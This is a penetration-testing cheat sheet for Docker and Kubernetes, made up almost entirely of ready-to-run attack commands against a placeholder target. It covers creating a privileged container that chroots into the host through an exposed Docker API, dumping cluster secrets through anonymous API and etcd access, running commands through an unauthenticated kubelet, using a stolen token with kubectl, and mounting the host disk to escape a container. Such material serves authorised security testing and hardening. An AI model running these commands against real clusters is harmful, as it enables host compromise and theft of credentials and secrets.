# 🐋 Docker & Kubernetes Security Testing

## Overview

Misconfigured container orchestration platforms expose APIs that can lead to full cluster compromise, host escape, and access to all secrets.

---

## Docker API Exposure

```bash
# Docker daemon on port 2375 (unauthenticated HTTP)
curl http://target.com:2375/v1.41/info
curl http://target.com:2375/v1.41/containers/json

# List images
curl http://target.com:2375/v1.41/images/json

# Create container and escape to host
curl -X POST http://target.com:2375/v1.41/containers/create \
  -H "Content-Type: application/json" \
  -d '{
    "Image": "alpine",
    "Cmd": ["chroot", "/host", "bash"],
    "Binds": ["/:/host:ro"],
    "Privileged": true
  }'
```

---

## Kubernetes API Server

```bash
# Default ports
6443  → HTTPS API server
8080  → HTTP API server (insecure, often disabled)
10250 → Kubelet HTTPS API
10255 → Kubelet read-only HTTP

# Check anonymous access
curl -k https://target.com:6443/
curl -k https://target.com:6443/api/v1/namespaces

# List all pods
curl -k https://target.com:6443/api/v1/pods

# List secrets (jackpot!)
curl -k https://target.com:6443/api/v1/secrets

# Service account token enumeration
curl -k https://target.com:6443/api/v1/namespaces/default/serviceaccounts
```

---

## Kubelet API (Port 10250)

```bash
# Anonymous access (unauthenticated)
curl -k https://target.com:10250/pods
curl -k https://target.com:10250/runningpods/

# Execute command in container (if allowed)
curl -k -X POST "https://target.com:10250/exec/default/POD_NAME/CONTAINER_NAME" \
  -d "input=1&output=1&tty=1&command=id"
```

---

## Kubernetes Dashboard

```bash
# Common paths
http://target.com:8001/api/v1/namespaces/kubernetes-dashboard/services/https:kubernetes-dashboard:/proxy/
# Or via kubectl proxy

# Skip button → access without login (old versions)
# CVE-2018-18264 – Unauthenticated access
```

---

## Secrets Extraction

```bash
# List secrets via kubectl (if you have token)
kubectl --server=https://target.com:6443 \
        --token=STOLEN_TOKEN \
        --insecure-skip-tls-verify \
        get secrets -A -o json

# Read a secret
kubectl get secret SECRET_NAME -o jsonpath='{.data}'
# Decode base64 values
echo "dXNlcjpwYXNz" | base64 -d
```

---

## Container Escape via Privileged Mode

```bash
# If running in a privileged container:
# Check cgroups to find host device
cat /proc/1/cgroup
# Mount host filesystem
mkdir /host
mount /dev/sda1 /host
chroot /host
```

---

## etcd Exposure (Port 2379/2380)

etcd stores all Kubernetes secrets:

```bash
# Check if etcd is accessible
curl http://target.com:2379/v2/keys/?recursive=true

# With etcdctl
etcdctl --endpoints=http://target.com:2379 get / --prefix --keys-only
etcdctl --endpoints=http://target.com:2379 get /registry/secrets --prefix
```

---

## Checklist

- [ ] Scan for Docker API on port 2375 (unauth) and 2376 (TLS)
- [ ] Check Kubernetes API port 6443 for anonymous access
- [ ] Check Kubelet port 10250 for unauthenticated command execution
- [ ] Check Kubernetes Dashboard for skip/bypass login
- [ ] Check etcd on port 2379 for unauthenticated access
- [ ] Look for secrets in environment variables of running containers
- [ ] Test privileged container escape
- [ ] Check RBAC policies for over-permissive service accounts

---

## References

- [HackTricks - Docker](https://book.hacktricks.xyz/network-services-pentesting/2375-pentesting-docker)
- [HackTricks - Kubernetes](https://book.hacktricks.xyz/cloud-security/pentesting-kubernetes)
- [BadPods](https://github.com/BishopFox/badPods) – Kubernetes pod privilege escalation
- [Deepce](https://github.com/stealthcopter/deepce) – Docker enumeration + escape tool
